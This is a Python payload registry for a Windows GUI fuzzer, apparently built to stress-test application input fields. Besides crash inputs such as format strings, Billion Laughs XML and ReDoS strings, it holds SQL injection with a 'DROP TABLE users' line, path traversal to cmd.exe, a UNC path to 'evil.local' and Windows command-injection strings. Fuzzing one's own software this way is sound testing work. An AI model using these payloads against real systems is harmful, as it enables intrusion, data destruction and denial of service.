"""
payloads.py — Payload Registry
================================
Drop-in replacement for Excel. Payloads are generated at runtime as real
Python strings — no size limits, no encoding issues, no file format nonsense.

Each payload is a dict:
    {
        'id':    str   — unique ID used in reports
        'type':  str   — category label
        'data':  str   — the actual payload string
        'hint':  str   — which control type to target (informational)
        'notes': str   — what this is testing
    }

Used by fuzzer.py automatically when you pass --payloads instead of --excel:
    python fuzzer.py "MyApp" --payloads payloads.py --commit enter

You can also import and use directly:
    from payloads import get_payloads
    for p in get_payloads():
        print(p['id'], len(p['data']))
"""


# ══════════════════════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════════════════════

def repeat(seed: str, total_bytes: int) -> str:
    """Repeat seed until total_bytes chars."""
    if not seed:
        return ''
    reps = (total_bytes // len(seed)) + 1
    return (seed * reps)[:total_bytes]


def P(id, type, data, hint='All text fields', notes=''):
    """Shorthand payload constructor."""
    return {'id': id, 'type': type, 'data': data, 'hint': hint, 'notes': notes}


# ══════════════════════════════════════════════════════════════════════════════
# PAYLOAD GROUPS
# Each function returns a list of payload dicts.
# Add your own groups at the bottom.
# ══════════════════════════════════════════════════════════════════════════════

def ascii_floods():
    return [
        P('TC_ASCII_64K',       'Big ASCII 64KB',
          repeat('A', 65_536),
          notes='Baseline — most Win32 EM_LIMITTEXT defaults are below this'),

        P('TC_ASCII_256K',      'Big ASCII 256KB',
          repeat('A', 262_144),
          notes='Past virtually all default text limits'),

        P('TC_ASCII_1M',        'Big ASCII 1MB',
          repeat('A', 1_048_576),
          notes='Heap pressure — forces realloc chains'),

        P('TC_ASCII_4M',        'Big ASCII 4MB',
          repeat('A', 4_194_304),
          notes='Large heap alloc — likely to expose allocator bugs'),

        P('TC_ASCII_LONG_LINE', 'Single Long Line 32KB',
          repeat('A', 32_768),
          hint='Wrap-capable fields',
          notes='No newlines — tests line-buffer sizing'),

        P('TC_ASCII_ALT_AB',    'Alternating AB 64KB',
          repeat('AB', 65_536),
          notes='Alternating pattern — avoids run-length optimizations'),

        P('TC_ASCII_PRINTABLE', 'All Printable ASCII 256×',
          ''.join(chr(i) for i in range(0x20, 0x7F)) * 256,
          notes='Every printable ASCII char cycled 256 times'),
    ]


def format_strings():
    specifiers = '%s%n%p%x%x%08x%08x%08x%d%d%d%u%u%s%s%n%n%p%p'
    return [
        P('TC_FMTSTR_SHORT',  'Format String Short',
          specifiers * 5,
          hint='C/C++ printf-path fields',
          notes='Short format string — fast crash test'),

        P('TC_FMTSTR_LONG',   'Format String Long',
          specifiers * 200,
          hint='C/C++ printf-path fields',
          notes='Long format string — stack read exhaustion'),

        P('TC_FMTSTR_WIDE',   'Wide Format String',
          ('%ws%wn%wp' * 100),
          hint='Win32 WCHAR fields',
          notes='Wide-char format specifiers'),
    ]


def null_bytes():
    return [
        P('TC_NULL_START',   'NUL at Start',
          '\x00' + 'A' * 4096,
          hint='C-string fields',
          notes='NUL at position 0 — truncates C string immediately'),

        P('TC_NULL_MID',     'NUL in Middle',
          'A' * 2048 + '\x00' + 'A' * 2048,
          hint='C-string fields',
          notes='NUL mid-string — off-by-one in length calcs'),

        P('TC_NULL_FLOOD',   'NUL Byte Flood',
          '\x00' * 8192,
          hint='C-string fields',
          notes='All NULs — empty C string with 8KB allocation'),

        P('TC_NULL_MIXED',   'NUL Mixed Pattern',
          ('A\x00B\x00C\x00' * 2000),
          hint='C-string / WCHAR fields',
          notes='Alternating NUL — looks like UTF-16LE to naive parsers'),
    ]


def unicode_stress():
    # Zalgo — combining diacritics overload
    zalgo_unit = 'Z\u0300\u0301\u0302\u0303\u0308\u030A\u0316\u0317\u031C\u031D'

    # ZWJ family sequence
    zwj_unit = '\u200D\U0001F468\u200D\U0001F469\u200D\U0001F467'

    # Emoji set — mix of 1-codepoint and surrogate-pair emoji
    emoji_set = '💣🔥💯🧨💥😱👿💀🎯🔴⚠️🚨💢👊🔪'

    return [
        P('TC_UNI_ZALGO_MED',  'Zalgo Medium 8KB',
          repeat(zalgo_unit, 8_192),
          hint='Unicode-aware fields',
          notes='Combining diacritics — crashes naive render loops'),

        P('TC_UNI_ZALGO_BIG',  'Zalgo Large 64KB',
          repeat(zalgo_unit, 65_536),
          hint='Unicode-aware fields',
          notes='Large Zalgo — forces deep combining stack'),

        P('TC_UNI_RTL',        'RTL Override',
          repeat('\u202EevitcepSreP', 2_000),
          hint='Unicode-aware fields',
          notes='U+202E RTL override — bidi reorder OOB'),

        P('TC_UNI_ZWS',        'Zero Width Space Flood',
          repeat('A\u200B\u200C\u200D\uFEFF', 10_000),
          hint='Unicode-aware fields',
          notes='ZWS/ZWNJ/ZWJ/BOM mix — invisible char flood'),

        P('TC_UNI_BIDI',       'BIDI Isolate Flood',
          repeat('\u2066\u2067\u2068', 20_000),
          hint='Unicode-aware fields',
          notes='BIDI isolate markers — mismatched pairs'),

        P('TC_UNI_EMOJI_MED',  'Emoji Flood 8KB',
          repeat(emoji_set, 8_192),
          hint='Unicode-aware fields',
          notes='4-byte emoji — UTF-16 surrogate pair stress'),

        P('TC_UNI_EMOJI_BIG',  'Emoji Flood 64KB',
          repeat(emoji_set, 65_536),
          hint='Unicode-aware fields',
          notes='Large emoji flood — heap pressure on surrogate handling'),

        P('TC_UNI_SURR_UNPAIRED', 'Unpaired Surrogates',
          '\uD800\uD801\uD802\uDFFF' * 2_000,
          hint='Win32 WCHAR fields',
          notes='Unpaired surrogates — crashes UTF-16 normalizers'),

        P('TC_UNI_ZWJ_SEQ',    'ZWJ Sequence Flood',
          repeat(zwj_unit, 32_768),
          hint='Unicode-aware fields',
          notes='ZWJ family emoji — ligature engine stress'),

        P('TC_UNI_MIXED',      'Mixed Script Chaos',
          ('Hello\u0041\u0410\u05D0\u0627\u4E2D\uD55C' * 2_000),
          hint='Unicode-aware fields',
          notes='Latin/Cyrillic/Hebrew/Arabic/CJK/Korean mix'),

        P('TC_UNI_LONG_GRAPHEME', 'Long Grapheme Cluster',
          'A' + '\u0300' * 2_000,    # one base char + 2000 combining marks
          hint='Unicode-aware fields',
          notes='Single grapheme cluster with 2000 combining marks'),
    ]


def rtf_bombs():
    def make_rtf(depth: int) -> str:
        return (r'{\rtf1\ansi\deff0 '
                + r'{\b ' * depth
                + 'A' * 200
                + '}' * depth
                + '}')

    return [
        P('TC_RTF_SHALLOW', 'RTF Nested 1K deep',
          make_rtf(1_000),
          hint='RichEdit controls',
          notes='1K nested RTF groups'),

        P('TC_RTF_DEEP',    'RTF Nested 5K deep',
          make_rtf(5_000),
          hint='RichEdit controls',
          notes='5K nested groups — parser stack overflow'),

        P('TC_RTF_HUGE',    'RTF Nested 10K deep',
          make_rtf(10_000),
          hint='RichEdit controls',
          notes='10K groups — almost certain stack overflow'),
    ]


def redos():
    return [
        P('TC_REDOS_EMAIL',  'Email ReDoS',
          'a' * 50 + '@' + 'a' * 50 + '.' + 'a' * 50 + '!',
          hint='.NET/Regex validated fields',
          notes='Catastrophic backtracking on email pattern'),

        P('TC_REDOS_50K',    'Simple ReDoS 50K',
          'a' * 50_000 + '!',
          hint='.NET/Regex validated fields',
          notes='(a+)+ with non-matching tail — exponential backtrack'),

        P('TC_REDOS_100K',   'Simple ReDoS 100K',
          'a' * 100_000 + '!',
          hint='.NET/Regex validated fields',
          notes='Larger version — guaranteed hang on naive regex'),
    ]


def json_payloads():
    def deep_json(depth: int) -> str:
        return '{"a":' * depth + '"x"' + '}' * depth

    def big_array(count: int) -> str:
        return '[' + ','.join(['"' + 'A' * 50 + '"'] * count) + ']'

    return [
        P('TC_JSON_DEEP_10K',  'Deep JSON 10K',
          deep_json(10_000),
          hint='JSON parser fields',
          notes='10K deep nesting — parser stack overflow'),

        P('TC_JSON_DEEP_100K', 'Deep JSON 100K',
          deep_json(100_000),
          hint='JSON parser fields',
          notes='100K deep — certain stack overflow on recursive parsers'),

        P('TC_JSON_ARRAY_10K', 'JSON Array 10K elements',
          big_array(10_000),
          hint='JSON parser fields',
          notes='10K array — heap pressure'),

        P('TC_JSON_KEY_BOMB',  'JSON Key Bomb',
          '{' + ','.join([f'"{"k"*100}{i}":"{"v"*100}"' for i in range(5_000)]) + '}',
          hint='JSON parser fields',
          notes='5K unique long keys — hash table stress'),
    ]


def xml_payloads():
    billion_laughs = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE l['
        '<!ENTITY a "aaaaaaaaaa">'
        '<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
        '<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">'
        '<!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">'
        '<!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;">'
        '<!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;">'
        ']>'
        '<r>&f;</r>'
    )
    deep_elem = '<a>' * 100_000 + 'x' + '</a>' * 100_000

    return [
        P('TC_XML_BILLION',   'XML Billion Laughs',
          billion_laughs,
          hint='XML parser fields',
          notes='10^6 entity expansion — memory exhaustion'),

        P('TC_XML_DEEP_ELEM', 'XML Deep Element 100K',
          deep_elem,
          hint='XML parser fields',
          notes='100K deep element nesting — DOM stack overflow'),
    ]


def injection():
    return [
        P('TC_SQLI_BASIC',   'SQL Injection Basic',
          "' OR '1'='1'; -- " + "UNION SELECT NULL-- " * 20,
          hint='DB-backed fields',
          notes='OR 1=1 + UNION probe'),

        P('TC_SQLI_UNION',   'SQL Injection UNION',
          "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--" * 10,
          hint='DB-backed fields',
          notes='Wide UNION — column count enumeration'),

        P('TC_SQLI_STACKED', 'SQL Stacked Queries',
          "'; DROP TABLE users; SELECT * FROM users WHERE '1'='1",
          hint='DB-backed fields',
          notes='Stacked query attempt'),

        P('TC_PATH_TRAV',    'Path Traversal',
          '../' * 64 + 'windows/system32/cmd.exe\x00.txt',
          hint='File path fields',
          notes='../traversal + NUL extension bypass'),

        P('TC_PATH_UNC',     'UNC Path Injection',
          '\\\\evil.local\\share\\payload',
          hint='File path fields',
          notes='UNC path — forces NTLM auth or network call'),

        P('TC_CMD_INJ',      'Command Injection',
          '; whoami && id && dir && type C:\\Windows\\win.ini #',
          hint='Shell-invoked fields',
          notes='Windows command injection markers'),

        P('TC_CMD_PIPE',     'Pipe Injection',
          '| whoami | dir | type C:\\Windows\\win.ini',
          hint='Shell-invoked fields',
          notes='Pipe-based command injection'),
    ]


def binary_payloads():
    # All bytes 0x01–0xFF
    all_bytes = bytes(range(1, 256)).decode('latin-1')

    # Heap spray — ABCD pattern, recognisable in memory dumps
    heap_spray_4mb = repeat('ABCD', 4_194_304)

    # UTF-16LE BOM + 'A' encoded as LE
    utf16le = '\xFF\xFE' + '\x41\x00' * 16_384   # BOM + 32KB of LE 'A'

    # High unicode plane stress
    high_plane = ''.join(chr(c) for c in range(0x10000, 0x10100)) * 50

    return [
        P('TC_BYTE_SWEEP',   'All Bytes 0x01-FF',
          all_bytes * 100,
          hint='C-string / WCHAR fields',
          notes='Every non-null byte — finds bad byte handling'),

        P('TC_HEAP_SPRAY_4M', 'Heap Spray 4MB',
          heap_spray_4mb,
          notes='4MB ABCD — recognisable in memory dumps on crash'),

        P('TC_UTF16LE',      'UTF-16LE Blob in UTF-8 Field',
          utf16le,
          hint='UTF-8 decoded fields',
          notes='BOM + LE-encoded A — encoding mismatch crash'),

        P('TC_HIGH_PLANE',   'Unicode High Plane',
          high_plane,
          hint='Unicode-aware fields',
          notes='U+10000–U+10100 range — non-BMP handling'),
    ]


# ══════════════════════════════════════════════════════════════════════════════
# REGISTRY — controls which groups run and in what order
# Comment out groups you don't want
# ══════════════════════════════════════════════════════════════════════════════

def get_payloads() -> list:
    payloads = []
    payloads += ascii_floods()
    payloads += format_strings()
    payloads += null_bytes()
    payloads += unicode_stress()
    payloads += rtf_bombs()
    payloads += redos()
    payloads += json_payloads()
    payloads += xml_payloads()
    payloads += injection()
    payloads += binary_payloads()
    return payloads


# ══════════════════════════════════════════════════════════════════════════════
# CLI — run standalone to preview/validate payloads
# ══════════════════════════════════════════════════════════════════════════════

if __name__ == '__main__':
    import argparse
    parser = argparse.ArgumentParser(description='Preview payload registry')
    parser.add_argument('--list',   action='store_true', help='List all payloads with sizes')
    parser.add_argument('--show',   default=None,        help='Print full payload for given ID')
    parser.add_argument('--stats',  action='store_true', help='Summary stats')
    args = parser.parse_args()

    payloads = get_payloads()

    if args.list or (not args.show and not args.stats):
        print(f"\n{'ID':<30} {'Type':<35} {'Size':>12}  Notes")
        print('-' * 100)
        for p in payloads:
            size = len(p['data'])
            size_str = (f"{size//1024}KB" if size >= 1024 else f"{size}B").rjust(6)
            print(f"  {p['id']:<28} {p['type']:<35} {size_str}  {p['notes'][:50]}")
        print(f"\nTotal: {len(payloads)} payloads")

    if args.show:
        for p in payloads:
            if p['id'] == args.show:
                print(f"\nID    : {p['id']}")
                print(f"Type  : {p['type']}")
                print(f"Size  : {len(p['data'])} chars")
                print(f"Hint  : {p['hint']}")
                print(f"Notes : {p['notes']}")
                print(f"\nPayload preview (first 200 chars):")
                print(repr(p['data'][:200]))
                break
        else:
            print(f"ID '{args.show}' not found")

    if args.stats:
        total    = sum(len(p['data']) for p in payloads)
        largest  = max(payloads, key=lambda p: len(p['data']))
        smallest = min(payloads, key=lambda p: len(p['data']))
        print(f"\nPayload stats:")
        print(f"  Count   : {len(payloads)}")
        print(f"  Total   : {total:,} chars ({total//1024//1024}MB)")
        print(f"  Largest : {largest['id']} — {len(largest['data'])//1024}KB")
        print(f"  Smallest: {smallest['id']} — {len(smallest['data'])} chars")